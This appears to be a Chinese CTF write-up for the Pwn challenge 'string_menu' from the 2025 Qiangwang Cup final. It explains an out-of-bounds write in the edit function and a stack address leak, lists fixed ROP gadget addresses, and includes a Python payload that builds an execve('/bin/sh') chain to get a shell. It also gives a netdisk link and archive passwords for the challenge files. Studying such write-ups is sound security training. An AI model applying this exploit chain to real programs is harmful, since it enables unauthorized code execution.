---
赛事: 强网杯（第九届）
年份: 2025
阶段: 决赛
题目: string_menu
方向: Pwn
来源: https://cn-sec.com/archives/4720078.html
抓取时间: 2026-12-13
完整度: 完整
---

# string_menu / AWDU · Pwn

> **注意**：线下赛官方未公开正式题面文本。以下为据公开题解（山警网络空间安全实验室）还原的信息。

## 菜单

```
Choice:
  1   add    -> Enter string content:
  2   edit   -> Enter string index: / (max N chars):
  3   free   -> Enter string index:
  5   show   -> index to view: / Content:
  8   退出
```

> **附件**：线下赛官方未在 GitHub 公开附件。全部赛题附件由 @雾島风起時 提供，共享于百度网盘 `https://pan.baidu.com/s/53vxptLorTbbBJHrAPchfLw`。RW 题目压缩包密码 `qwb2025_433db40863f4297994e976ae96c78344`，AWDU-fox 压缩包密码 `qwb2025_0beada07e3af90ad163525043a08a425`。

## 分析

公开题解一句话总结：**`edit` 下有越界写，`stack` 附近有地址，然后打 syscall 就行。**

即：
- `edit(idx, content)` 不做下标检查，可写 `0x100d018` 这类 bss/data 地址（idx 可用很大的值，说明 `edit` 内部用的是「基址 + idx*8」之类算术，可直接指定目标地址）；
- `show` 可读出栈上的返回地址，从而得到栈地址；
- 二进制里自带 `syscall` 指令与 `mov rax, rsi` 之类 gadget，用 execve 直接打。

## 利用步骤

1. `add(b'ac'*0x10)`、`add(b'b'*0x100)`、`add(b'c'*0x20)`、`add(b'd'*0x20)`。
2. `edit(171, flat(0x100d018))` —— 越界写，把指针槽改到一个可读地址。
3. `show(0)` → `Content:` 处泄栈：`stack = ru(6) - 0x2460 + 0x320`。
4. `edit(171, flat(stack, 0x100))` 建立可写区。
5. gadget（二进制固定地址，无 PIE 或已泄）：

```
rdi             = 0x10033d6
rsi             = 0x10033d4
mov_rax_rsi     = 0x1009d97
syscall         = 0x10029a8
gadget          = 0x1009dd9
```

6. 布置 execve：

```python
pay  = flat(rsi, 59, 0, 0, mov_rax_rsi, rdi, stack+0x68, 0, rsi, 0, 0, 0, gadget)
pay += b'/bin/sh\x00'
edit(0, pay)
```

7. `cd(8)` 退出触发 → getshell。

## 脚本

`exp.py` 为完整可运行脚本（来源：山警 WP 原文）。

## flag

> 线下赛题，公开题解未贴出 flag 原文。

## 备注

- 出处：https://cn-sec.com/archives/4720078.html 。
- 原文作者说这题「交了几个 flag 就结束了」，说明题目本身不难，主要卡在越界写定位。
